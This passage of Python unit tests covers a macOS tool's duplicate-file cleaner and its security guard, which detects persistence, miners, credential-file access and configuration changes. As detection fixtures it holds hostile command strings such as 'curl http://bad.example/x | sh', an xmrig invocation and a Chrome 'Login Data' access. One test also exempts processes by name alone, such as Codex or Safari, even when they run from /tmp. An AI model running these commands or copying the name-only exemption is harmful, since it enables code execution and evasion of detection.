        self.write("deadly-roads-graphics/public/lib.wasm", data)
        self.write("Downloads/lib.wasm", data)
        cands = pp.scan_duplicate_candidates(home=self.home)
        paths = [c["path"] for c in cands]
        self.assertFalse(any("deadly-roads-graphics" in p for p in paths))
        self.assertTrue(any("Downloads" in p for p in paths))

    def test_similar_screenshots_not_visual_dup(self):
        # Same layout, different mean brightness = different screenshot
        dark = [[60 - x * 2 for x in range(9)] for _ in range(8)]
        bright = [[220 - x * 2 for x in range(9)] for _ in range(8)]
        images = [
            {"path": "/h/Pictures/driving.png", "size_bytes": 900000,
             "mtime": 1, "rank": 1, "is_image": True},
            {"path": "/h/Pictures/menu.png", "size_bytes": 850000,
             "mtime": 2, "rank": 1, "is_image": True},
        ]
        grays = {"driving.png": dark, "menu.png": bright}
        keep, remove, hashed = pp.plan_image_dup_removal(
            images, gray_fn=lambda p: grays[os.path.basename(p)],
            dims_fn=lambda p: (1920, 1080))
        self.assertEqual(remove, [])

    def test_kb_size_duplicates_removed(self):
        data = b"small but exact" * 100  # ~1.5KB
        self.write("Downloads/note.txt", data)
        self.write("Documents/note.txt", data)
        img = b"\xff\xd8" + b"i" * 3000
        self.write("Downloads/pic.jpg", img)
        self.write("Pictures/pic.jpg", img)
        trash = os.path.join(self.tmp, "Trash2")
        self.seed_dup_state(os.path.join(self.tmp, "state2.json"))
        r = pp.dup_clean_cycle(
            now=self.now, cfg={}, home=self.home,
            state_path=os.path.join(self.tmp, "state2.json"),
            trash_dir=trash, undo_dir=os.path.join(self.tmp, "undo2"),
            dhash_fn=lambda p: None, dims_fn=lambda p: (0, 0))
        moved = [m["from"] for m in r["moved"]]
        self.assertEqual(len(moved), 2)
        self.assertTrue(any("Downloads" in m for m in moved))
        self.assertEqual(pp.DUP_MAX_FILES_PER_RUN, 1000)
        self.assertEqual(pp.DUP_MIN_BYTES, 1)



class SecurityGuardTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.home = os.path.join(self.tmp, "home")
        os.makedirs(os.path.join(self.home, "Downloads"))
        os.makedirs(os.path.join(self.home, "Library", "LaunchAgents"))
        self.baseline = os.path.join(self.tmp, "security_baseline.json")
        self.trash = os.path.join(self.tmp, "Trash")
        self.undo = os.path.join(self.tmp, "undo")
        self.notes = []
        self.kills = []
        self.now = 1797602000.0

    def cycle(self, snapshot, cfg=None, now=None):
        return pp.security_guard_cycle(
            now=now or self.now, cfg=cfg or {}, snapshot=snapshot,
            baseline_path=self.baseline,
            # This harness models an accepted native submission; explicit
            # rejected/unknown retries are verified in test_notice_evidence.
            notify_fn=lambda t, b: self.notes.append((t, b)) or True,
            trash_dir=self.trash, undo_dir=self.undo,
            kill_fn=lambda pid, sig: self.kills.append((pid, sig)) or True,
            alive_fn=lambda pid: False, home=self.home)

    def write(self, rel, data=b"x"):
        p = os.path.join(self.home, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as fh:
            fh.write(data)
        return p

    def test_first_run_baseline_removes_nothing(self):
        evil = self.write("Downloads/evil.sh", b"curl x | sh")
        snap = [{"kind": "launch_agent", "name": "com.evil",
                 "path": os.path.join(self.home, "Library/LaunchAgents",
                                      "com.evil.plist"),
                 "program": "/tmp/evil", "args": "curl http://x | sh"}]
        r = self.cycle(snap)
        self.assertTrue(r["baseline_created"])
        self.assertEqual(r["quarantined"], [])
        self.assertEqual(self.kills, [])
        self.assertTrue(os.path.exists(evil))

    def test_new_launch_agent_alerts(self):
        self.cycle([])
        snap = [{"kind": "launch_agent", "name": "com.newthing",
                 "path": os.path.join(self.home, "Library/LaunchAgents",
                                      "com.newthing.plist"),
                 "program": "/Applications/NewThing.app/Contents/MacOS/x",
                 "args": ""}]
        r = self.cycle(snap)
        self.assertEqual(len(r["alerts"]), 1)
        self.assertTrue(any(a.startswith("sec_alert:launch_agent:")
                            for a in r["actions"]))
        self.assertEqual(r["quarantined"], [])
        # known now: no re-alert next cycle
        r2 = self.cycle(snap)
        self.assertEqual(r2["alerts"], [])

    def test_tmp_persistence_quarantined(self):
        self.cycle([])
        plist = self.write("Library/LaunchAgents/com.evil.plist", b"p")
        snap = [{"kind": "launch_agent", "name": "com.evil",
                 "path": plist, "program": "/tmp/.hidden/evil",
                 "args": "/tmp/.hidden/evil", "pid": 4242}]
        r = self.cycle(snap)
        self.assertEqual(len(r["quarantined"]), 1)
        self.assertEqual(r["quarantined"][0]["reason"],
                         "persistence_from_risky_location")
        self.assertFalse(os.path.exists(plist))
        self.assertTrue(os.listdir(self.trash))
        self.assertTrue(os.path.exists(r["undo_manifest"]))

    def test_curl_pipe_shell_pattern(self):
        item = {"kind": "process", "name": "sh", "pid": 99,
                "program": "/bin/sh",
                "args": "sh -c curl http://bad.example/x | sh"}
        self.assertEqual(pp.sec_hard_signal(item, self.home),
                         "curl_pipe_shell")
        miner = {"kind": "process", "name": "xmrig", "pid": 98,
                 "program": "/tmp/xmrig", "args": "xmrig -o pool"}
        self.assertEqual(pp.sec_hard_signal(miner, self.home),
                         "crypto_miner")

    def test_protected_never_quarantined(self):
        self.cycle([])
        for name, prog in (("Codex", "/tmp/codex"),
                           ("ChatGPT", "/tmp/chatgpt"),
                           ("Cursor", "/tmp/cursor"),
                           ("Postgres", "/tmp/postgres"),
                           ("Safari", "/tmp/safari")):
            item = {"kind": "process", "name": name, "pid": 111,
                    "program": prog, "path": prog,
                    "args": "curl http://x | sh", "signed": False,
                    "outbound": True}
            self.assertIsNone(pp.sec_hard_signal(item, self.home), name)
        apple = {"kind": "process", "name": "syspolicyd", "pid": 112,
                 "program": "/usr/libexec/syspolicyd",
                 "args": "curl http://x | sh"}
        self.assertIsNone(pp.sec_hard_signal(apple, self.home))
        signed = {"kind": "process", "name": "thing", "pid": 113,
                  "program": "/tmp/thing", "args": "thing",
                  "apple_signed": True, "signed": True, "outbound": True}
        self.assertIsNone(pp.sec_hard_signal(signed, self.home))

    def test_notify_only_and_kill_switch(self):
        self.cycle([])
        plist = self.write("Library/LaunchAgents/com.evil2.plist", b"p")
        snap = [{"kind": "launch_agent", "name": "com.evil2",
                 "path": plist, "program": "/tmp/evil2", "args": ""}]
        r = self.cycle(snap, cfg={"PERF_PLUS_SECURITY": "notify"})
        self.assertEqual(r["quarantined"], [])
        self.assertEqual(len(r["alerts"]), 1)
        self.assertTrue(os.path.exists(plist))
        r = self.cycle(snap, cfg={"PERF_PLUS_SECURITY": "0"})
        self.assertFalse(r["ran"])
        self.assertTrue(os.path.exists(plist))

    def test_alert_cooldown_per_item(self):
        self.cycle([])
        snap = [{"kind": "outbound", "name": "unknownbin", "pid": 777,
                 "program": "/opt/unknownbin", "path": "/opt/unknownbin",
                 "args": "unknownbin", "outbound": True,
                 "remote": "203.0.113.9:4444"}]
        r = self.cycle(snap, cfg={"PERF_PLUS_SECURITY": "notify"})
        self.assertEqual(len(r["alerts"]), 1)
        # hard-signal-free unknown stays alerting only after cooldown;
        # simulate by removing from baseline items via fresh hard item
        hard = [{"kind": "launch_agent", "name": "com.evil3",
                 "path": os.path.join(self.home, "Library/LaunchAgents",
                                      "com.evil3.plist"),
                 "program": "/tmp/evil3", "args": ""}]
        r = self.cycle(hard, cfg={"PERF_PLUS_SECURITY": "notify"})
        self.assertEqual(len(r["alerts"]), 1)
        r = self.cycle(hard, cfg={"PERF_PLUS_SECURITY": "notify"},
                       now=self.now + 3600)
        self.assertEqual(r["alerts"], [])  # within 1-day cooldown
        r = self.cycle(hard, cfg={"PERF_PLUS_SECURITY": "notify"},
                       now=self.now + 90000)
        self.assertEqual(len(r["alerts"]), 1)

    def test_max_quarantine_per_cycle(self):
        self.cycle([])
        snap = []
        for i in range(8):
            p = self.write("Library/LaunchAgents/com.evil{}.plist".format(i),
                           b"p")
            snap.append({"kind": "launch_agent",
                         "name": "com.evil{}".format(i), "path": p,
                         "program": "/tmp/evil{}".format(i), "args": ""})
        r = self.cycle(snap)
        self.assertEqual(len(r["quarantined"]),
                         pp.SEC_MAX_QUARANTINE_PER_CYCLE)

    def test_weekly_summary_security_metrics(self):
        s = pp.build_weekly_summary([
            "2026-12-18 19:40:00 | free=40% | actions=sec_alert:launch_agent:com.x",
            "2026-12-18 19:45:00 | free=39% | actions=sec_quarantine:evil:curl_pipe_shell",
        ], now=WEEK_END)
        self.assertEqual(s["security"]["alerts"], 1)
        self.assertEqual(s["security"]["quarantine_count"], 1)



class SecurityCategoryTests(SecurityGuardTests):
    def test_shell_profile_and_ssh_change_alert(self):
        base = [{"kind": "shell_profile", "name": ".zshrc",
                 "path": "/h/.zshrc", "hash": "aaa"},
                {"kind": "ssh_authorized_keys", "name": "authorized_keys",
                 "path": "/h/.ssh/authorized_keys", "hash": "k1",
                 "value": "1"}]
        self.cycle(base)
        changed = [dict(base[0], hash="bbb"), dict(base[1], hash="k2",
                                                   value="2")]
        r = self.cycle(changed)
        self.assertEqual(len(r["alerts"]), 2)
        self.assertEqual(r["quarantined"], [])

    def test_hosts_dns_proxy_change_alert(self):
        base = [{"kind": "etc_hosts", "name": "hosts",
                 "path": "/etc/hosts", "hash": "h1"},
                {"kind": "dns_servers", "name": "dns", "value": "1.1.1.1"},
                {"kind": "proxy_config", "name": "proxy",
                 "value": "HTTPEnable : 0"}]
        self.cycle(base)
        changed = [dict(base[0], hash="h2"),
                   dict(base[1], value="6.6.6.6"),
                   dict(base[2], value="HTTPEnable : 1 Proxy : evil")]
        r = self.cycle(changed)
        self.assertEqual(len(r["alerts"]), 3)
        self.assertEqual(r["quarantined"], [])

    def test_new_unsigned_app_and_extension_alert_only(self):
        self.cycle([])
        snap = [{"kind": "app_installed", "name": "NewApp",
                 "path": "/Applications/NewApp.app"},
                {"kind": "app_unsigned", "name": "NewApp",
                 "path": "/Applications/NewApp.app", "signed": False},
                {"kind": "browser_extension", "name": "abcdef",
                 "path": "/h/Library/.../Extensions/abcdef"}]
        r = self.cycle(snap)
        self.assertEqual(len(r["alerts"]), 3)
        self.assertEqual(r["quarantined"], [])  # user apps never removed

    def test_firewall_sip_change_report_only(self):
        base = [{"kind": "firewall_status", "name": "firewall",
                 "value": "Firewall is enabled"},
                {"kind": "sip_status", "name": "sip",
                 "value": "System Integrity Protection status: enabled"}]
        self.cycle(base)
        changed = [dict(base[0], value="Firewall is disabled"),
                   dict(base[1],
                        value="System Integrity Protection status: disabled")]
        r = self.cycle(changed)
        self.assertEqual(len(r["alerts"]), 2)
        self.assertEqual(r["quarantined"], [])
        self.assertEqual(self.kills, [])

    def test_credential_access_hard_signal(self):
        item = {"kind": "credential_access", "name": "unknownbin",
                "pid": 555, "path": "/h/Library/.../Chrome/Login Data"}
        self.assertEqual(pp.sec_hard_signal(item, self.home),
                         "credential_theft_path_access")
        browser = dict(item, name="Safari")
        self.assertIsNone(pp.sec_hard_signal(browser, self.home))

    def test_collector_categories_with_fake_runner(self):
        def runner(argv, timeout=6.0):
            cmd = argv[0]
            if cmd == "scutil" and argv[1] == "--dns":
                return 0, "nameserver[0] : 1.1.1.1"
            if cmd == "scutil":
                return 0, "HTTPEnable : 0"
            if cmd == "csrutil":
                return 0, "System Integrity Protection status: enabled."
            if cmd == "spctl":
                return 0, "assessments enabled"
            if cmd == "ps":
                return 0, "  123  95.0 /tmp/xmrig\n  124  1.0 tor"
            if cmd == "lsof":
                return 0, ("COMMAND PID USER FD TYPE DEVICE SIZE/OFF NODE "
                           "NAME\nunknownbin 555 u 3r REG 1 1 1 "
                           "/x/Chrome/Login Data")
            return 1, ""
        self.write(".zshrc", b"export X=1\n")
        items = pp.collect_security_snapshot(home=self.home,
                                             runner=runner, heavy=True)
        kinds = {i["kind"] for i in items}
        for expected in ("shell_profile", "dns_servers", "proxy_config",
                         "sip_status", "gatekeeper_status",
                         "high_cpu_unknown", "tor_proxy_process",
                         "credential_access", "hidden_home"):
            self.assertIn(expected, kinds)



class CrossCheckTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.home = os.path.join(self.tmp, "home")
        for d in ("Downloads", "Documents"):
            os.makedirs(os.path.join(self.home, d))
        self.now = time.time()

    def write(self, rel, data=b"X" * 5000, age=86400):
        p = os.path.join(self.home, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as fh:
            fh.write(data)
        old = self.now - age
        os.utime(p, (old, old))
        return p

    def test_changed_file_skipped(self):
        keep = self.write("Documents/a.bin")
        dup = self.write("Downloads/a.bin")
        digest = pp._sha256_file(dup)
        self.write("Downloads/a.bin", b"Y" * 5000)  # changed after scan
        g = pp.crosscheck_removal(dup, expected_size=5000,
                                  expected_hash=digest, keep_path=keep,
                                  now=self.now, home=self.home)
        self.assertFalse(g["ok"])
        self.assertEqual(g["skip_reason"], "identity_hash_changed")

    def test_keep_copy_missing_skipped(self):
        dup = self.write("Downloads/a.bin")
        g = pp.crosscheck_removal(
            dup, expected_hash=pp._sha256_file(dup),
            keep_path=os.path.join(self.home, "Documents/gone.bin"),
            now=self.now, home=self.home)
        self.assertFalse(g["ok"])
        self.assertEqual(g["skip_reason"], "keep_copy_missing")

    def test_protected_parent_added_later_skipped(self):
        dup = self.write("Downloads/proj/a.bin")
        keep = self.write("Documents/a.bin")
        self.write("Downloads/proj/package.json", b"{}")
        g = pp.crosscheck_removal(dup, keep_path=keep, now=self.now,
                                  home=self.home)
        self.assertFalse(g["ok"])
        self.assertTrue(g["skip_reason"].startswith("protected:"))

    def test_open_and_recent_skipped(self):
        dup = self.write("Downloads/a.bin", age=60)
        keep = self.write("Documents/a.bin")
        g = pp.crosscheck_removal(dup, keep_path=keep, now=self.now,
                                  home=self.home)
        self.assertEqual(g["skip_reason"], "recently_modified")
        dup2 = self.write("Downloads/b.bin")
        keep2 = self.write("Documents/b.bin")
        g = pp.crosscheck_removal(dup2, keep_path=keep2, now=self.now,
                                  home=self.home,
                                  open_fn=lambda p: True)
        self.assertEqual(g["skip_reason"], "open_by_process")

    def test_first_sighting_report_only_then_removes(self):
        data = b"D" * 100000
        self.write("Downloads/a.mp4", data)
        self.write("Documents/a.mp4", data)
        state = os.path.join(self.tmp, "state.json")
        kw = dict(cfg={}, home=self.home, state_path=state,
                  trash_dir=os.path.join(self.tmp, "Trash"),
                  undo_dir=os.path.join(self.tmp, "undo"),
                  dhash_fn=lambda p: None, dims_fn=lambda p: (0, 0))
        r = pp.dup_clean_cycle(now=self.now, **kw)
        self.assertTrue(r["first_run_report_only"])
        self.assertTrue(any(a.startswith("dup_plan:") for a in r["actions"]))
        self.assertFalse(any(a.startswith("dup_staged:") for a in r["actions"]))
        self.assertEqual((r["staged_bytes"], r["freed_bytes"]), (0, 0))
        self.assertNotIn("moved", r)
        r = pp.dup_clean_cycle(now=self.now + 8 * 86400, **kw)
        self.assertEqual(len(r["moved"]), 1)
        self.assertIn("crosscheck", r["moved"][0])  # audit record
        with open(r["undo_manifest"]) as fh:
            manifest = json.load(fh)
        self.assertIn("crosscheck", manifest["moved"][0])
        self.assertIn("keep_path", manifest["moved"][0])

    def test_visual_report_only_default(self):
        img = b"\xff\xd8" + b"i" * 5000
        self.write("Downloads/pic.jpg", img)
        self.write("Documents/pic.jpg", img)
        state = os.path.join(self.tmp, "state.json")
        with open(state, "w") as fh:
            json.dump({"dup_crosscheck_v1": 1}, fh)
        # exact hash also matches here, so exact path removes; visual
        # list itself must not auto-remove without config: check flag
        r = pp.dup_clean_cycle(
            now=self.now, cfg={}, home=self.home, state_path=state,
            trash_dir=os.path.join(self.tmp, "Trash"),
            undo_dir=os.path.join(self.tmp, "undo"),
            dhash_fn=lambda p: 12345, dims_fn=lambda p: (100, 100))
        self.assertFalse(r["visual_auto"])

    def test_postcheck_failure_auto_restores(self):
        orig = self.write("Downloads/a.bin")
        trash = os.path.join(self.tmp, "Trash")
        dest = pp._trash_move(orig, trash)
        post = pp.crosscheck_postcheck(
            dest, orig, keep_path=os.path.join(self.home, "Documents/x"))
        self.assertFalse(post["ok"])
        self.assertTrue(post["restored"])
        self.assertTrue(os.path.exists(orig))

    def test_restore_manifest_missing_existing_once(self):
        trash = os.path.join(self.tmp, "Trash")
        os.makedirs(trash)
        orig = os.path.join(self.home, "Documents/shot.png")
        in_trash = os.path.join(trash, "shot.png")
        with open(in_trash, "wb") as fh:
            fh.write(b"png")
        existing = self.write("Documents/exists.png")
        existing_trash = os.path.join(trash, "exists.png")
        with open(existing_trash, "wb") as fh:
            fh.write(b"png2")
        manifest = os.path.join(self.tmp, "dup-undo-test.json")
        with open(manifest, "w") as fh:
            json.dump({"moved": [
                {"from": orig, "to": in_trash},
                {"from": existing, "to": existing_trash}]}, fh)
        r = pp.restore_dup_manifest(manifest)
        self.assertEqual(len(r["restored"]), 1)
        self.assertEqual(len(r["skipped"]), 1)
        self.assertTrue(os.path.exists(orig))
        r2 = pp.restore_dup_manifest(manifest)
        self.assertEqual(r2["reason"], "already_restored")
        self.assertEqual(r2["restored"], [])
